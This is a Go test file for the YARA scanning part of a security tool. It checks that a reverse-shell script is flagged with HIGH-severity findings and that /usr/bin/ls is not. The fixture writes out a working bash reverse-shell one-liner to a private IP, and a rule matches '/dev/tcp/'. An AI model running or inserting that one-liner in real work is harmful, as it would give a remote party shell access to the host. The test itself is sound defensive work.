//go:build yara

package scan

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/perch/perch/internal/intel"
)

func TestYara(t *testing.T) {
	dir := t.TempDir()
	shell := filepath.Join(dir, "x.sh")
	os.WriteFile(shell, []byte("#!/bin/sh\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"), 0o755)
	y, err := LoadYara([]string{"../../rules/yara"}, []intel.YaraRule{
		{Name: "feed", Source: "otx", Text: `rule feed_rule { strings: $a = "/dev/tcp/" condition: $a and filename == "x.sh" }`},
		{Name: "broken", Source: "otx", Text: `rule broken { condition: nope }`},
	})
	if err != nil {
		t.Fatal(err)
	}
	defer y.Close()
	if len(y.Skipped()) != 1 || y.Count() < 10 {
		t.Fatalf("count=%d skipped=%v", y.Count(), y.Skipped())
	}
	s := New(Config{Yara: y})
	r := s.ScanPath(shell)
	names := map[string]bool{}
	for _, m := range r.Yara {
		names[m.Rule] = true
	}
	if !names["PERCH_Reverse_Shell_Script"] || !names["feed_rule"] {
		t.Fatalf("matches: %+v", r.Yara)
	}
	// One alert per matched rule, each naming the specific YARA rule in its ID.
	al := Findings(r)
	if len(al) != len(r.Yara) {
		t.Fatalf("want one finding per match (%d), got %d: %+v", len(r.Yara), len(al), al)
	}
	ids := map[string]bool{}
	for _, a := range al {
		ids[a.Meta.ID] = true
		if a.Meta.Severity.String() != "HIGH" {
			t.Errorf("severity: %+v", a.Meta)
		}
		if got := a.Meta.ID; len(got) < len("YARA_MATCH:") || got[:len("YARA_MATCH:")] != "YARA_MATCH:" {
			t.Errorf("rule ID %q is not YARA_MATCH-prefixed", got)
		}
	}
	if !ids["YARA_MATCH:PERCH_Reverse_Shell_Script"] || !ids["YARA_MATCH:feed_rule"] {
		t.Errorf("finding IDs do not name the rules: %v", ids)
	}
	if r := s.ScanPath("/usr/bin/ls"); len(r.Yara) != 0 {
		t.Errorf("false positive on ls: %+v", r.Yara)
	}
}
